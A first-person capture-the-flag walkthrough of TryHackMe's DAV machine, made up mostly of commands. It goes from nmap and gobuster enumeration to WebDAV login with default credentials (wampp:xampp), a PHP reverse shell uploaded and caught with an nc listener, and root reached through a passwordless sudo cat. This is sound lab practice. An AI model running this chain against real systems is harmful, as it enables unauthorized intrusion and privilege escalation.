Description
This project is my step-by-step walkthrough of exploiting the DAV machine on TryHackMe. My objective was to gain full control over the target machine, starting from no access, and ultimately obtain the root flag.
I conducted service enumeration, found a WebDAV directory protected by default credentials, uploaded a PHP reverse shell to get a foothold, and then escalated privileges to root by abusing sudo permissions.

My Approach and Commands
1. Scanning open ports with nmap
nmap -sC -sV -oN scan1 10.201.92.148
2. Enumerating directories using gobuster
gobuster dir -u http://10.201.92.148/ -w /usr/share/wordlists/dirb/common.txt -t 30
3. Accessing WebDAV with default credentials
curl -u wampp:xampp http://10.201.92.148/webdav/
4. Connecting with cadaver and uploading reverse shell
cadaver http://10.201.92.148/webdav/
# Login with:
# Username: wampp
# Password: xampp

put php-reverse-shell.php
5. Starting netcat listener and triggering reverse shell
nc -lvnp 1234
# Then open in browser:
http://10.201.92.148/webdav/php-reverse-shell.php
6. Upgrading shell and reading user flag
python -c 'import pty; pty.spawn("/bin/bash")'
export TERM=xterm
cd /home/merlin
cat user.txt
7. Checking sudo privileges and obtaining root flag
sudo -l
sudo cat /root/root.txt
Conclusion
This challenge emphasized the importance of thorough enumeration and checking for default credentials. The WebDAV service was a critical entry point, allowing me to upload and execute a PHP shell. The ability to run /bin/cat via sudo without a password made privilege escalation straightforward. Overall, this project helped me practice a full exploit chain — from initial access to root — and reinforced key penetration testing techniques.
